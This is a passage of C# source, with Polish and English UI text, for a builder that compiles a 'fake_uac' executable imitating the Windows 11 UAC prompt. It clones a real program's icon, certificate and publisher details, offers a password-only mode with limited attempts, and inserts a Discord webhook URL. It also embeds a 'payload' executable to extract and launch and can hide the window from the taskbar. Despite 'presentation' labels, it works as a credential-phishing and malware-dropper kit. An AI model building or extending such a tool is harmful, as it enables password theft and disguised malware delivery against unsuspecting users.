        pnlCloneSection.Controls.Add(lblCloneDesc);
        RegText(lblCloneDesc,
            "Pobiera nazwę programu, wydawcę (lub Nieznany), pełny certyfikat (wraz ze szczegółami i drzewkiem), pochodzenie pliku, ikonę .exe oraz właściwości.",
            "Imports program name, publisher (or Unknown), full certificate (with details & path tree), file origin, .exe icon, and file properties.");
        cly += 38;

        chkCloneIcon = AddCheck(pnlCloneSection, "Klonuj ikonę .exe", true, W, ref cly, "Clone .exe icon");
        chkCloneCert = AddCheck(pnlCloneSection, "Klonuj certyfikat (wraz ze szczegółami i drzewkiem)", true, W, ref cly, "Clone certificate (with details & tree)");
        chkCloneProps = AddCheck(pnlCloneSection, "Klonuj właściwości pliku (opis, firma, wersje, daty)", true, W, ref cly, "Clone file properties (description, company, versions, dates)");

        Button btnCloneFromExe = new Button();
        btnCloneFromExe.Text = "Klonuj dane z pliku .exe...";
        btnCloneFromExe.Location = new Point(10, cly);
        btnCloneFromExe.Size = new Size(240, 30);
        btnCloneFromExe.Font = new Font("Segoe UI", 9f, FontStyle.Bold);
        btnCloneFromExe.Cursor = Cursors.Hand;
        pnlCloneSection.Controls.Add(btnCloneFromExe);
        RegText(btnCloneFromExe, "Klonuj dane z pliku .exe...", "Clone data from .exe...");

        Button btnResetAllDefaults = new Button();
        btnResetAllDefaults.Text = "Przywróć wszystkie domyślne";
        btnResetAllDefaults.Location = new Point(260, cly);
        btnResetAllDefaults.Size = new Size(230, 30);
        btnResetAllDefaults.Font = new Font("Segoe UI", 9f);
        btnResetAllDefaults.Cursor = Cursors.Hand;
        pnlCloneSection.Controls.Add(btnResetAllDefaults);
        RegText(btnResetAllDefaults, "Przywróć wszystkie domyślne", "Reset all to defaults");
        btnResetAllDefaults.Click += delegate(object s, EventArgs ev) { ResetAllToDefaults(); };
        cly += 38;
        pnlCloneSection.Height = cly;

        btnCloneFromExe.Click += delegate(object s, EventArgs ev)
        {
            try
            {
                using (OpenFileDialog ofd = new OpenFileDialog())
                {
                    ofd.Title = S("Wybierz plik .exe do sklonowania", "Select .exe file to clone from");
                    ofd.Filter = S("Programy (*.exe)|*.exe|Wszystkie pliki|*.*", "Executables (*.exe)|*.exe|All files|*.*");
                    if (ofd.ShowDialog() == DialogResult.OK && File.Exists(ofd.FileName))
                        CloneFromExe(ofd.FileName);
                }
            } catch { }
        };

        Action relayoutAdv = delegate()
        {
            content.SuspendLayout();
            bool showHex = (cmbFbTopColor.SelectedIndex == 2);
            pnlFbCustomHex.Visible = showHex;
            pnlPresetsSection.Top = showHex ? (pnlFbCustomHex.Bottom + 6) : (pnlFbCustomHex.Top + 6);

            bool showBlink = (cmbBlinkMode.SelectedIndex == 1);
            pnlBlinkCustom.Visible = showBlink;

            cmbCertDelayMode.Parent.SuspendLayout();
            int nextY = showBlink ? (pnlBlinkCustom.Bottom + 6) : pnlBlinkCustom.Top;
            // Przesuń etykietę i ComboBox dla opóźnienia certyfikatu poniżej pnlBlinkCustom
            int idxDelayCombo = pnlTimingSection.Controls.IndexOf(cmbCertDelayMode);
            if (idxDelayCombo > 0)
            {
                Control lblDelay = pnlTimingSection.Controls[idxDelayCombo - 1];
                lblDelay.Top = nextY;
                cmbCertDelayMode.Top = lblDelay.Bottom + 2;
                nextY = cmbCertDelayMode.Bottom + 8;
            }
            pnlCertDelayCustom.Top = nextY;
            bool showCertDelay = (cmbCertDelayMode.SelectedIndex == 1);
            pnlCertDelayCustom.Visible = showCertDelay;
            pnlTimingExtra.Top = showCertDelay ? (pnlCertDelayCustom.Bottom + 6) : nextY;
            pnlTimingSection.Height = pnlTimingExtra.Bottom + 10;
            cmbCertDelayMode.Parent.ResumeLayout(true);

            pnlTimingSection.Top = pnlPresetsSection.Bottom + 4;
            pnlCloneSection.Top = pnlTimingSection.Bottom + 6;
            content.Height = pnlCloneSection.Bottom + 12;
            content.ResumeLayout(true);
        };

        relayoutAdv();

        cmbFbTopColor.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            try { relayoutAdv(); } catch { }
        };
        cmbBlinkMode.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            try { relayoutAdv(); } catch { }
        };
        cmbCertDelayMode.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            try { relayoutAdv(); } catch { }
        };
    }

    // ─── Pomocniki UI ─────────────────────────────────────────────────────────
    static TextBox AddTextField(Control parent, string label, string defaultValue, int W, ref int y, string enLabel = null)
    {
        Label l = new Label();
        l.Text = label;
        l.Location = new Point(10, y);
        l.AutoSize = true;
        l.MaximumSize = new Size(W, 0);
        l.Font = new Font("Segoe UI", 9);
        parent.Controls.Add(l);
        if (enLabel != null) RegText(l, label, enLabel);
        y += Math.Max(18, l.PreferredHeight) + 2;

        TextBox tb = new TextBox();
        tb.Text = defaultValue;
        tb.Location = new Point(10, y);
        tb.Size = new Size(W, 26);
        tb.Font = new Font("Segoe UI", 10);
        parent.Controls.Add(WrapBordered(tb, new Padding(6, 4, 6, 3)));
        y += 32;
        return tb;
    }

    static TextBox AddFilePicker(Control parent, string label, string filter, int W, ref int y, string enLabel = null)
    {
        Label l = new Label();
        l.Text = label;
        l.Location = new Point(10, y);
        l.AutoSize = true;
        l.MaximumSize = new Size(W, 0);
        l.Font = new Font("Segoe UI", 9);
        parent.Controls.Add(l);
        if (enLabel != null) RegText(l, label, enLabel);
        y += Math.Max(18, l.PreferredHeight) + 2;

        TextBox tb = new TextBox();
        tb.Location = new Point(10, y);
        tb.Size = new Size(W - 105, 26);
        tb.Font = new Font("Segoe UI", 10);
        parent.Controls.Add(WrapBordered(tb, new Padding(6, 4, 6, 3)));

        Button b = new Button();
        b.Text = "Wybierz...";
        b.Location = new Point(10 + W - 100, y - 1);
        b.Size = new Size(100, 28);
        RegText(b, "Wybierz...", "Browse...");
        TextBox target = tb;
        string filt = filter;
        b.Click += delegate(object s, EventArgs e)
        {
            try
            {
                OpenFileDialog ofd = new OpenFileDialog();
                ofd.Filter = filt;
                if (ofd.ShowDialog() == DialogResult.OK)
                    target.Text = ofd.FileName;
            }
            catch { }
        };
        parent.Controls.Add(b);
        y += 32;
        return tb;
    }

    static CheckBox AddCheck(Control parent, string text, bool defaultValue, int W, ref int y, string enText = null)
    {
        CheckBox cb = new CheckBox();
        cb.Text = text;
        cb.Location = new Point(10, y);
        cb.AutoSize = true;    // dopasowuje szerokość do tekstu — nic się nie obcina
        cb.Checked = defaultValue;
        cb.Font = new Font("Segoe UI", 10);
        parent.Controls.Add(cb);
        if (enText != null) RegText(cb, text, enText);
        y += 26;
        return cb;
    }

    static ComboBox AddCombo(Control parent, string label, string[] items, int selectedIndex, int W, ref int y, string enLabel = null, string[] enItems = null)
    {
        Label l = new Label();
        l.Text = label;
        l.Location = new Point(10, y);
        l.AutoSize = true;
        l.MaximumSize = new Size(W, 0);
        l.Font = new Font("Segoe UI", 9);
        parent.Controls.Add(l);
        if (enLabel != null) RegText(l, label, enLabel);
        y += Math.Max(18, l.PreferredHeight) + 2;

        ThemedComboBox cmb = new ThemedComboBox();
        cmb.IsDark = delegate() { return isUiDark; };
        foreach (string it in items) cmb.Items.Add(it);
        cmb.DropDownStyle = ComboBoxStyle.DropDownList;
        cmb.SelectedIndex = Math.Min(selectedIndex, items.Length - 1);
        cmb.Location = new Point(10, y);
        cmb.Size = new Size(W, 26);
        cmb.Font = new Font("Segoe UI", 10);
        if (enItems != null && enItems.Length == items.Length)
            RegComboItems(cmb, items, enItems);

        // Rozszerz listę rozwijaną, żeby najdłuższy tekst się zmieścił
        try
        {
            using (Graphics gTmp = cmb.CreateGraphics())
            {
                int maxW = W;
                foreach (string it in items)
                {
                    int w = (int)gTmp.MeasureString(it, cmb.Font).Width + 30;
                    if (w > maxW) maxW = w;
                }
                cmb.DropDownWidth = maxW;
            }
        }
        catch { }

        // Tooltip na combobox i na każdej opcji — pokaże pełny tekst po najechaniu
        try
        {
            ToolTip tt = new ToolTip();
            tt.AutoPopDelay = 10000;
            tt.InitialDelay = 300;
            tt.ReshowDelay = 200;
            cmb.SelectedIndexChanged += delegate(object s, EventArgs ev)
            {
                try
                {
                    if (cmb.SelectedItem != null)
                        tt.SetToolTip(cmb, cmb.SelectedItem.ToString());
                } catch { }
            };
            // Ustaw tooltip startowy od razu
            if (cmb.SelectedItem != null)
                tt.SetToolTip(cmb, cmb.SelectedItem.ToString());
        }
        catch { }

        parent.Controls.Add(cmb);
        y += 34;
        return cmb;
    }

    // ─── GŁÓWNA AKCJA — kompilacja ────────────────────────────────────────────
    static void OnCompile(object sender, EventArgs e)
    {
        btnCompile.Enabled = false;
        lblStatus.ForeColor = Color.Gray;
        lblStatus.Text = S("Przygotowanie...", "Preparing...");
        Application.DoEvents();

        string tmpCs = null;
        string tmpAsmInfoCs = null;
        string exeIconFinal = null;
        string tmpManifest = null;
        string diagOutPath = "";
        string diagArgs = "";
        int diagExitCode = 0;
        bool diagCscRan = false;
        string diagStdout = "";
        string diagStderr = "";
        bool retryBuiltInAfter = false;
        lastErrorReport = null;
        lastErrorSummary = null;
        lblStatus.Cursor = Cursors.Default;
        try
        {
            // 0. Sprawdź obecność kompilatora Microsoft csc.exe (lub pozwól go wskazać)
            if (!EnsureCscCompiler())
            {
                lblStatus.ForeColor = isUiDark ? Color.FromArgb(255, 110, 110) : Color.FromArgb(200, 0, 0);
                lblStatus.Text = S(
                    "Anulowano — nie wskazano kompilatora Microsoft csc.exe (.NET Framework v4.0.30319).",
                    "Cancelled — Microsoft csc.exe compiler (.NET Framework v4.0.30319) was not provided.");
                return;
            }

            // 1. Sprawdź czy fake_uac.cs jest w folderze
            if (!File.Exists(SOURCE_CS))
                throw new Exception(S(
                    "Nie znaleziono pliku fake_uac.cs w folderze:\n" + FOLDER,
                    "Could not find fake_uac.cs in folder:\n" + FOLDER));

            // 2. Wczytaj kod źródłowy
            string code = File.ReadAllText(SOURCE_CS, Encoding.UTF8);

            // 3. Zbierz wartości z formularza
            string rawProgName = (chkCustomProgWrap != null && chkCustomProgWrap.Checked && txtProgNameWrap != null)
                ? txtProgNameWrap.Text
                : txtProgName.Text;
            string progNameEsc  = Esc(rawProgName);
            string publisherEsc = Esc(txtPublisher.Text);
            string originEsc    = Esc(txtOrigin.Text);
            string dialogIcon   = txtDialogIcon.Text.Trim().Trim('"');
            string exeIcon      = txtExeIcon.Text.Trim().Trim('"');
            bool   hide         = chkHideTaskbar.Checked;

            // 4. Podmiana tekstów w kodzie (regex matchuje całą linię z przypisaniem)
            code = ReplaceAssignment(code, "PROG_NAME",
                "\"" + progNameEsc + "\"");

            code = ReplaceAssignment(code, "PUBLISHER",
                "\"" + publisherEsc + "\"");
            // cmbPublisherType: 0 = Zweryfikowany, 1 = Wydawca
            code = ReplaceAssignment(code, "PUBLISHER_VERIFIED",
                cmbPublisherType.SelectedIndex == 0 ? "true" : "false");

            code = ReplaceAssignment(code, "FILE_ORIGIN",
                "\"Pochodzenie pliku: " + originEsc + "\"");

            // 5. Ikona dialogu — albo null, albo ścieżka
            string iconExpr;
            if (string.IsNullOrEmpty(dialogIcon))
                iconExpr = "null";
            else
            {
                if (!File.Exists(dialogIcon))
                    throw new Exception("Plik ikony okienka nie istnieje:\n" + dialogIcon);
                iconExpr = "@\"" + dialogIcon.Replace("\"", "\"\"") + "\"";
            }
            code = ReplaceAssignment(code, "ICON_PATH", iconExpr);

            // 6. Przełącznik paska zadań
            code = ReplaceAssignment(code, "SHOW_IN_TASKBAR",
                hide ? "false" : "true");

            // 6a. Język (auto / pl / en)
            string langMode;
            switch (cmbLang.SelectedIndex)
            {
                case 1:  langMode = "pl"; break;
                case 2:  langMode = "en"; break;
                default: langMode = "auto"; break;
            }
            code = ReplaceAssignment(code, "LANG_MODE", "\"" + langMode + "\"");

            // 6b. Motyw (auto / light / dark)
            string themeMode;
            switch (cmbTheme.SelectedIndex)
            {
                case 1:  themeMode = "light"; break;
                case 2:  themeMode = "dark";  break;
                default: themeMode = "auto";  break;
            }
            code = ReplaceAssignment(code, "THEME_MODE", "\"" + themeMode + "\"");

            // 6c. Tryb koloru pasa (default / beta / custom)
            string topColor;
            switch (cmbTopColor.SelectedIndex)
            {
                case 1:  topColor = "beta";   break;
                case 2:  topColor = "custom"; break;
                default: topColor = "default"; break;
            }
            code = ReplaceAssignment(code, "TOP_COLOR_MODE", "\"" + topColor + "\"");

            // HEX koloru dla trybu "custom"
            string hex = txtCustomTopHex.Text.Trim();
            if (string.IsNullOrEmpty(hex)) hex = "#E7E7E7";
            code = ReplaceAssignment(code, "CUSTOM_TOP_COLOR_HEX",
                "\"" + Esc(hex) + "\"");

            // 6d. Liczba prób
            int attempts = (int)numAttempts.Value;
            code = ReplaceAssignment(code, "MAX_ATTEMPTS", attempts.ToString());

            // 6e. Tryb "tylko hasło" oraz "sama zgoda (Tak/Nie)"
            code = ReplaceAssignment(code, "PASSWORD_ONLY",
                chkPasswordOnly.Checked ? "true" : "false");
            code = ReplaceAssignment(code, "CONSENT_ONLY",
                (chkConsentOnly != null && chkConsentOnly.Checked) ? "true" : "false");

            // 6f. Pokaż linię "Domena: ..."
            code = ReplaceAssignment(code, "SHOW_DOMAIN",
                chkShowDomain.Checked ? "true" : "false");

            // Nazwa domeny (po polsku; LoadLanguage w fake_uac zamieni "Domena:" na "Domain:" w trybie EN)
            string domainName = txtDomainName.Text.Trim();
            if (string.IsNullOrEmpty(domainName)) domainName = "PREZENTACJA";
            code = ReplaceAssignment(code, "DOMAIN",
                "\"Domena: " + Esc(domainName) + "\"");

            // Discord Webhook URL (podmiana niezależnie od tego, czy w nawiasach coś już jest czy nie)
            string webhookVal = (txtDiscordWebhook != null) ? txtDiscordWebhook.Text.Trim() : "";
            string webhookReplacement = "string webhookUrl = \"" + Esc(webhookVal) + "\"; //HERE DISCORD WEBHOOK MIDDLE";
            bool webhookReplaced = false;
            code = Regex.Replace(
                code,
                @"string\s+webhookUrl\s*=\s*""(?:[^""\\]|\\.)*""\s*;\s*//HERE DISCORD WEBHOOK MIDDLE",
                delegate(Match m) { webhookReplaced = true; return webhookReplacement; }
            );
            if (!webhookReplaced)
            {
                code = ReplaceAssignment(code, "webhookUrl", "\"" + Esc(webhookVal) + "\"");
            }

            // Blokada danych osobistych (Wlaczona //TUTAJBLOKADA — niezależnie od miejsca i bieżącej wartości)
            if (chkBlokadaDanych != null)
            {
                string lockLine = "public static readonly bool Wlaczona = " + (chkBlokadaDanych.Checked ? "true" : "false") + "; //TUTAJBLOKADA";
                code = Regex.Replace(
                    code,
                    @"public\s+static\s+readonly\s+bool\s+Wlaczona\s*=\s*(?:true|false)\s*;\s*//\s*TUTAJBLOKADA",
                    delegate(Match m) { return lockLine; }
                );
            }

            // Zawijanie długiej nazwy programu
            code = ReplaceAssignment(code, "WRAP_PROG_NAME",
                chkWrapProgName.Checked ? "true" : "false");

            // ── PRESETY ODSTĘPÓW ──
            // 0 = Oryginalny UAC – długi (default), 1 = Oryginalny UAC – krótki, 2 = Customowy
            int preset = cmbSpacingPreset.SelectedIndex;
            int[] vals;
            if (preset == 0)
            {
                // ORIGINAL UAC — DŁUGI (dokładnie jak oryginalne Win11 UAC, zmierzone piksel po pikselu)
                vals = new int[] { 15, 16, 20, 46, 60, 64, 22, 48, 50 };
            }
            else if (preset == 1)
            {
                // ORIGINAL UAC — KRÓTKI (zwarte proporcje VM, ~70% wysokości Długi)
                vals = new int[] { 16, 22, 20, 32, 28, 44, 20, 38, 36 };
            }
            else
            {
                // CUSTOM — wartości z numericUpDownów użytkownika
                vals = new int[] {
                    (int)numSpcTopPad.Value,
                    (int)numSpcAfterProgName.Value,
                    (int)numSpcPubToOrigin.Value,
                    (int)numSpcOriginToLink.Value,
                    (int)numSpcLinkToPrompt.Value,
                    (int)numSpcPromptHeight.Value,
                    (int)numSpcLabelToField.Value,
                    (int)numSpcFieldHeight.Value,
                    (int)numSpcPassToDomain.Value
                };
            }
            // DIALOG_H i TOP_BAND — dostrojone do każdego presetu, żeby nie było pustych przestrzeni
            if (preset == 0)
            {
                // DŁUGI: VM-matching, dialog 680px, yellow band 140px (3-linijkowe pytanie)
                code = ReplaceAssignment(code, "DIALOG_H",  "680");
                code = ReplaceAssignment(code, "TOP_BAND",  "140");
            }
            else if (preset == 1)
            {
                // KRÓTKI: zwarte proporcje VM, dialog ~540px
                code = ReplaceAssignment(code, "DIALOG_H",  "540");
                code = ReplaceAssignment(code, "TOP_BAND",  "120");
            }
            else
            {
                // CUSTOM: defaulty z kodu
                code = ReplaceAssignment(code, "DIALOG_H",  "503");
                code = ReplaceAssignment(code, "TOP_BAND",  "112");
            }

            code = ReplaceAssignment(code, "SPC_TOP_PAD",         vals[0].ToString());
            code = ReplaceAssignment(code, "SPC_AFTER_PROGNAME",  vals[1].ToString());
            code = ReplaceAssignment(code, "SPC_PUB_TO_ORIGIN",   vals[2].ToString());
            code = ReplaceAssignment(code, "SPC_ORIGIN_TO_LINK",  vals[3].ToString());
            code = ReplaceAssignment(code, "SPC_LINK_TO_PROMPT",  vals[4].ToString());
            code = ReplaceAssignment(code, "SPC_PROMPT_HEIGHT",   vals[5].ToString());
            code = ReplaceAssignment(code, "SPC_LABEL_TO_FIELD",  vals[6].ToString());
            code = ReplaceAssignment(code, "SPC_FIELD_HEIGHT",    vals[7].ToString());
            code = ReplaceAssignment(code, "SPC_PASS_TO_DOMAIN",  vals[8].ToString());

            // ── ZAKŁADKA POŁOŻENIE ──
            // Pozycja okna: PROCENTY rozdzielczości (działa na każdym ekranie)
            if (chkPosManual.Checked)
            {
                code = ReplaceAssignment(code, "DIALOG_POS_CUSTOM",   "true");
                code = ReplaceAssignment(code, "DIALOG_OFFSET_X_PCT", numOffsetX.Value.ToString());
                code = ReplaceAssignment(code, "DIALOG_OFFSET_Y_PCT", numOffsetY.Value.ToString());
                // Manualna wysokość nadpisuje DIALOG_H wybrany przez preset
                code = ReplaceAssignment(code, "DIALOG_H",            numDialogH.Value.ToString());
            }
            else
            {
                // Default: 0% w poziomie, 7% poniżej środka (jak prawdziwy UAC)
                code = ReplaceAssignment(code, "DIALOG_POS_CUSTOM",   "false");
                code = ReplaceAssignment(code, "DIALOG_OFFSET_X_PCT", "0");
                code = ReplaceAssignment(code, "DIALOG_OFFSET_Y_PCT", "7");
            }

            // Pozycja POL/ENG wskaźnika (procenty)
            string langPosMode;
            switch (cmbLangPos.SelectedIndex)
            {
                case 1:  langPosMode = "oryginal"; break;
                case 2:  langPosMode = "custom";   break;
                default: langPosMode = "default";  break;
            }
            code = ReplaceAssignment(code, "LANG_IND_MODE",  "\"" + langPosMode + "\"");
            code = ReplaceAssignment(code, "LANG_IND_X_PCT", numLangX.Value.ToString());
            code = ReplaceAssignment(code, "LANG_IND_Y_PCT", numLangY.Value.ToString());

            // 6g. GOTOWY PRESET (zawsze Preset 2 — oryginalne UAC)
            code = ReplaceAssignment(code, "UI_PRESET", "\"v2\"");

            // 6h. TIMING (zakładka Zaawansowane -> TIMING)
            int blinkMs = (cmbBlinkMode.SelectedIndex == 1) ? (int)numBlinkMs.Value : 160;
            code = ReplaceAssignment(code, "BLINK_DELAY_MS", blinkMs.ToString());
            int certDelayMs = (cmbCertDelayMode.SelectedIndex == 1) ? (int)numCertDelayMs.Value : 220;
            code = ReplaceAssignment(code, "CERT_DELAY_MS", certDelayMs.ToString());
            if (numSoundDelayMs != null)
                code = ReplaceAssignment(code, "SOUND_DELAY_MS", ((int)numSoundDelayMs.Value).ToString());
            if (numOpenDelayMs != null)
                code = ReplaceAssignment(code, "OPEN_DELAY_MS", ((int)numOpenDelayMs.Value).ToString());
            if (numCloseDelayMs != null)
                code = ReplaceAssignment(code, "CLOSE_DELAY_MS", ((int)numCloseDelayMs.Value).ToString());
            if (numAltF4DelayMs != null)
                code = ReplaceAssignment(code, "ALT_F4_CLOSE_DELAY_MS", ((int)numAltF4DelayMs.Value).ToString());
            if (numDialogShowDelayMs != null)
                code = ReplaceAssignment(code, "DIALOG_SHOW_DELAY_MS", ((int)numDialogShowDelayMs.Value).ToString());
            if (numLaunchDelayMs != null)
                code = ReplaceAssignment(code, "LAUNCH_DELAY_MS", ((int)numLaunchDelayMs.Value).ToString());
            if (numAutoCloseSec != null)
                code = ReplaceAssignment(code, "AUTO_CLOSE_SEC", ((int)numAutoCloseSec.Value).ToString());

            // 6h2. TEKSTY / WYGLĄD / DŹWIĘK UAC
            if (txtCustomQuestion != null)
                code = ReplaceAssignment(code, "CUSTOM_QUESTION", "\"" + Esc(txtCustomQuestion.Text.Trim()) + "\"");
            if (txtCustomYesLabel != null)
                code = ReplaceAssignment(code, "CUSTOM_YES_LABEL", "\"" + Esc(txtCustomYesLabel.Text.Trim()) + "\"");
            if (txtCustomNoLabel != null)
                code = ReplaceAssignment(code, "CUSTOM_NO_LABEL", "\"" + Esc(txtCustomNoLabel.Text.Trim()) + "\"");
            if (txtCustomErrorMsg != null)
                code = ReplaceAssignment(code, "CUSTOM_ERROR_MSG", "\"" + Esc(txtCustomErrorMsg.Text.Trim()) + "\"");
            if (txtCustomDetailsLink != null)
                code = ReplaceAssignment(code, "CUSTOM_DETAILS_LINK", "\"" + Esc(txtCustomDetailsLink.Text.Trim()) + "\"");
            if (numDialogWidth != null)
                code = ReplaceAssignment(code, "DIALOG_W", ((int)numDialogWidth.Value).ToString());
            int ovAlpha = (chkCustomOverlayAlpha != null && chkCustomOverlayAlpha.Checked && numOverlayAlpha != null)
                ? (int)numOverlayAlpha.Value : -1;
            code = ReplaceAssignment(code, "CUSTOM_OVERLAY_ALPHA", ovAlpha.ToString());
            if (txtCustomAccentHex != null)
                code = ReplaceAssignment(code, "CUSTOM_ACCENT_HEX", "\"" + Esc(txtCustomAccentHex.Text.Trim()) + "\"");
            foreach (ColorSlot cs in customColorSlots)
                if (cs.Box != null)
                    code = ReplaceAssignment(code, cs.CodeVar, "\"" + Esc(cs.Box.Text.Trim()) + "\"");
            string soundModeStr = "default";
            if (cmbUacSoundMode != null)
            {
                if (cmbUacSoundMode.SelectedIndex == 1) soundModeStr = "custom";
                else if (cmbUacSoundMode.SelectedIndex == 2) soundModeStr = "none";
            }
            code = ReplaceAssignment(code, "UAC_SOUND_MODE", "\"" + soundModeStr + "\"");

            // 6i. CERTYFIKAT (zakładka Certyfikat)
            code = ReplaceAssignment(code, "SHOW_CERT_LINK", chkShowCertLink.Checked ? "true" : "false");
            StringBuilder purpJoined = new StringBuilder();
            foreach (object it in lstCertPurposes.Items)
            {
                string line = (it ?? "").ToString().Trim();
                if (!string.IsNullOrEmpty(line))
                {
                    if (purpJoined.Length > 0) purpJoined.Append("\n");
                    purpJoined.Append(line);
                }
            }
            code = ReplaceAssignment(code, "CERT_PURPOSES",   "\"" + Esc(purpJoined.ToString()) + "\"");
            code = ReplaceAssignment(code, "CERT_ISSUED_TO",  "\"" + Esc(txtCertIssuedTo.Text.Trim()) + "\"");
            code = ReplaceAssignment(code, "CERT_ISSUED_BY",  "\"" + Esc(txtCertIssuedBy.Text.Trim()) + "\"");
            code = ReplaceAssignment(code, "CERT_VALID_FROM", "\"" + Esc(txtCertValidFrom.Text.Trim()) + "\"");
            code = ReplaceAssignment(code, "CERT_VALID_TO",   "\"" + Esc(txtCertValidTo.Text.Trim()) + "\"");
            code = ReplaceAssignment(code, "CERT_ROOT_CA",    "\"" + Esc(txtCertRootCa.Text.Trim()) + "\"");
            code = ReplaceAssignment(code, "CERT_CHAIN_NODES", "\"" + Esc(clonedCertChainNodes ?? "") + "\"");
            code = ReplaceAssignment(code, "CERT_STATUS",     "\"" + Esc(txtCertStatus.Text.Trim()) + "\"");

            string serialVal = (certDetailRows != null && certDetailRows.Count > 1) ? certDetailRows[1][3] : "";
            string thumbVal  = "";
            if (certDetailRows != null)
            {
                for (int ri = 0; ri < certDetailRows.Count; ri++)
                {
                    if (certDetailRows[ri].Length > 3 && (certDetailRows[ri][2] == "Odcisk palca" || certDetailRows[ri][2] == "Thumbprint"))
                    { thumbVal = certDetailRows[ri][3]; break; }
                }
            }
            code = ReplaceAssignment(code, "CERT_SERIAL",     "\"" + Esc(serialVal) + "\"");
            code = ReplaceAssignment(code, "CERT_THUMBPRINT", "\"" + Esc(thumbVal) + "\"");

            string detailsDataStr = "";
            if (certDetailsModified && certDetailRows != null)
            {
                StringBuilder detSb = new StringBuilder();
                foreach (string[] r in certDetailRows)
                {
                    if (detSb.Length > 0) detSb.Append("\n");
                    string fullClean = (r[4] ?? "").Replace("\r\n", "<NL>").Replace("\n", "<NL>").Replace("||", " ");
                    detSb.Append(r[0]).Append("||")
                         .Append(r[1]).Append("||")
                         .Append((r[2] ?? "").Replace("||", " ")).Append("||")
                         .Append((r[3] ?? "").Replace("||", " ")).Append("||")
                         .Append(fullClean);
                }
                detailsDataStr = detSb.ToString();
            }
            code = ReplaceAssignment(code, "CERT_DETAILS_DATA", "\"" + Esc(detailsDataStr) + "\"");

            // 6j. FALLBACK (zakładka Zaawansowane) — używane gdy AUTO coś popsuje
            string fbLang     = (cmbFbLang.SelectedIndex    == 1) ? "en"   : "pl";
            string fbTheme    = (cmbFbTheme.SelectedIndex   == 1) ? "dark" : "light";
            string fbTopColor;
            switch (cmbFbTopColor.SelectedIndex)
            {
                case 1:  fbTopColor = "beta"; break;
                case 2:  fbTopColor = "custom"; break;
                default: fbTopColor = "default"; break;
            }
            string fbHex = txtFbCustomTopHex.Text.Trim();
            if (string.IsNullOrEmpty(fbHex)) fbHex = "#E7E7E7";
            code = ReplaceAssignment(code, "FALLBACK_LANG",      "\"" + fbLang + "\"");
            code = ReplaceAssignment(code, "FALLBACK_THEME",     "\"" + fbTheme + "\"");
            code = ReplaceAssignment(code, "FALLBACK_TOP_COLOR", "\"" + fbTopColor + "\"");
            code = ReplaceAssignment(code, "FALLBACK_CUSTOM_TOP_COLOR_HEX", "\"" + Esc(fbHex) + "\"");
            string fbPayloadErr = (cmbFbPayloadErr != null && cmbFbPayloadErr.SelectedIndex == 1) ? "message" : "silent";
            code = ReplaceAssignment(code, "FALLBACK_PAYLOAD_ERR", "\"" + fbPayloadErr + "\"");

            string payloadPath = txtPayloadExe.Text.Trim().Trim('"');
            string payloadOrigName = "";
            if (!string.IsNullOrEmpty(payloadPath))
            {
                if (!File.Exists(payloadPath))
                    throw new Exception(S(
                        "Plik prezentacyjny .exe nie istnieje:\n" + payloadPath,
                        "Selected presentation .exe does not exist:\n" + payloadPath));
                payloadOrigName = Path.GetFileName(payloadPath);
            }
            code = ReplaceAssignment(code, "PAYLOAD_ORIG_NAME", "\"" + Esc(payloadOrigName) + "\"");
            string payloadBehavior = "launch";
            if (cmbPayloadBehavior != null)
            {
                if (cmbPayloadBehavior.SelectedIndex == 1) payloadBehavior = "extract";
                else if (cmbPayloadBehavior.SelectedIndex == 2) payloadBehavior = "extract_launch";
                else if (cmbPayloadBehavior.SelectedIndex == 3) payloadBehavior = "extract_launch_msg";
            }
            code = ReplaceAssignment(code, "PAYLOAD_BEHAVIOR", "\"" + payloadBehavior + "\"");
            string extractMode = "suffix";
            if (cmbExtractNameMode != null)
            {
                if (cmbExtractNameMode.SelectedIndex == 1) extractMode = "prefix";
                else if (cmbExtractNameMode.SelectedIndex == 2) extractMode = "custom_name";
            }
            string extractText = (txtExtractNameText != null) ? txtExtractNameText.Text.Trim() : "_wypakowany";
            code = ReplaceAssignment(code, "PAYLOAD_EXTRACT_MODE", "\"" + extractMode + "\"");
            code = ReplaceAssignment(code, "PAYLOAD_EXTRACT_TEXT", "\"" + Esc(extractText) + "\"");

            // 7. Zapisz tymczasowy .cs w %TEMP% (oryginał fake_uac.cs nietknięty)
            tmpCs = Path.Combine(Path.GetTempPath(),
                                        "fake_uac_build_" + DateTime.Now.Ticks + ".cs");
            File.WriteAllText(tmpCs, code, new UTF8Encoding(false));

            if (chkPropsEnabled != null && chkPropsEnabled.Checked)
                tmpAsmInfoCs = WriteTempAssemblyInfo();

            // 8. Zbuduj nazwę wyjściową
            string outName = txtOutputName.Text.Trim();
            if (string.IsNullOrEmpty(outName)) outName = "moj_fake_uac.exe";
            if (!outName.EndsWith(".exe", StringComparison.OrdinalIgnoreCase)) outName += ".exe";

            if (string.Equals(outName, "fake_uac.exe", StringComparison.OrdinalIgnoreCase))
                throw new Exception("Nazwa 'fake_uac.exe' jest zarezerwowana (oryginał).\nWybierz inną nazwę.");
            if (string.Equals(outName, "kompilator.exe", StringComparison.OrdinalIgnoreCase))
                throw new Exception("Nie mogę nadpisać samego kompilatora.\nWybierz inną nazwę.");

            string outPath = Path.Combine(FOLDER, outName);
            diagOutPath = outPath;

            lblStatus.Text = S("Kompilacja...", "Compiling...");
            Application.DoEvents();

            // 9. Zbuduj argumenty dla csc.exe
            StringBuilder args = new StringBuilder();
            args.Append("/nologo /target:winexe ");
            args.Append("/r:System.Windows.Forms.dll /r:System.Drawing.dll /r:System.dll ");

            // Osadź dźwięk UAC w exe (domyślny uac.wav, własny .wav lub brak przy wyciszeniu)
            if (cmbUacSoundMode != null && cmbUacSoundMode.SelectedIndex == 1)
            {
                string customWav = (txtCustomWavPath != null) ? txtCustomWavPath.Text.Trim() : "";
                if (!string.IsNullOrEmpty(customWav) && File.Exists(customWav))
                    args.Append("/resource:\"" + customWav + "\",uac.wav ");
                else if (!string.IsNullOrEmpty(customWav))
                    throw new Exception(S("Wybrany plik dźwiękowy .wav nie istnieje:\n" + customWav, "Selected .wav audio file does not exist:\n" + customWav));
            }
            else if (cmbUacSoundMode == null || cmbUacSoundMode.SelectedIndex == 0)
            {
                string wavPath = Path.Combine(FOLDER, "uac.wav");
                if (!File.Exists(wavPath) && !string.IsNullOrEmpty(ASSET_DIR))
                    wavPath = Path.Combine(ASSET_DIR, "uac.wav");
                if (File.Exists(wavPath))
